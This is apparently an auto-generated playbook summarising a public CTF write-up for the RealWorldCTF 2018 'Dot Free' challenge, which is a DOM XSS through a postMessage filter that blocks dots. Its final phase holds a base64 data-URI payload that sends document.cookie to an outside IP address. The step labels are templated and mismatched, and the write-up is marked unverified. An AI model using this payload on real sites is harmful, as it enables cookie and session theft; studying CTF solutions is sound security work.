# Dot Free

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-68E26E3E46B73833`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/RealWorldCTF-2018/DotFree.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/RealWorldCTF-2018/DotFree.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2018
**Difficulty:** 

## Description

Public 2018 write-up for Dot Free.

## Concept

Reproduce the documented solution for Dot Free and recover the flag.

## Objective

Reproduce the documented solution for Dot Free and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** All the IP addresses and domain names have dots, but can you hack without dot?  
  
[http://{target_ip}/](http://{target_ip}/)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```js
function lls(src) {
        var el = document.createElement('script');
        if (el) {
            el.setAttribute('type', 'text/javascript');
            el.src = src;
            document.body.appendChild(el);
        }
    };
    function lce(doc, def, parent) {
        var el = null;
        if (typeof doc.createElementNS != "undefined") el = doc.createElementNS("http://www.w3.org/1999/xhtml", def[0]);
        else if (typeof doc.createElement != "undefined") el = doc.createElement(def[0]);
        if (!el) return false;
        for (var i = 1; i < def.length; i++) el.setAttribute(def[i++], def[i]);
        if (parent) parent.appendChild(el);
        return el;
    };
    window.addEventListener('message', function (e) {
        if (e.data.iframe) {
            if (e.data.iframe && e.data.iframe.value.indexOf('.') == -1 && e.data.iframe.value.indexOf("//") == -1 && e.data.iframe.value.indexOf("。") == -1 && e.data.iframe.value && typeof(e.data.iframe != 'object')) {
                if (e.data.iframe.type == "iframe") {
                    lce(doc, ['iframe', 'width', '0', 'height', '0', 'src', e.data.iframe.value], parent);
                } else {
                    lls(e.data.iframe.value)
                }
            }
        }
    }, false);
    window.onload = function (ev) {
        postMessage(JSON.parse(decodeURIComponent(location.search.substr(1))), '*')
    }
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
if (e.data.iframe) {
            if (e.data.iframe && e.data.iframe.value.indexOf('.') == -1 && e.data.iframe.value.indexOf("//") == -1 && e.data.iframe.value.indexOf("。") == -1 && e.data.iframe.value && typeof(e.data.iframe != 'object'))

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
data:text/html;base64,

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
typeof(e.data.iframe) != 'object'

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** {"iframe":{"value":"data:text/html;base64,dmFyIHAgPSBuZXcgWE1MSHR0cFJlcXVlc3QoKTsgcC5vcGVuKCdHRVQnLCdodHRwOi8vMTk5LjI0Ny4yOC45MS9sb2wucGhwPz0nK2RvY3VtZW50LmNvb2tpZSk7IHAuc2VuZCgpOw=="}}

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/RealWorldCTF-2018/DotFree.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/RealWorldCTF-2018/DotFree.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
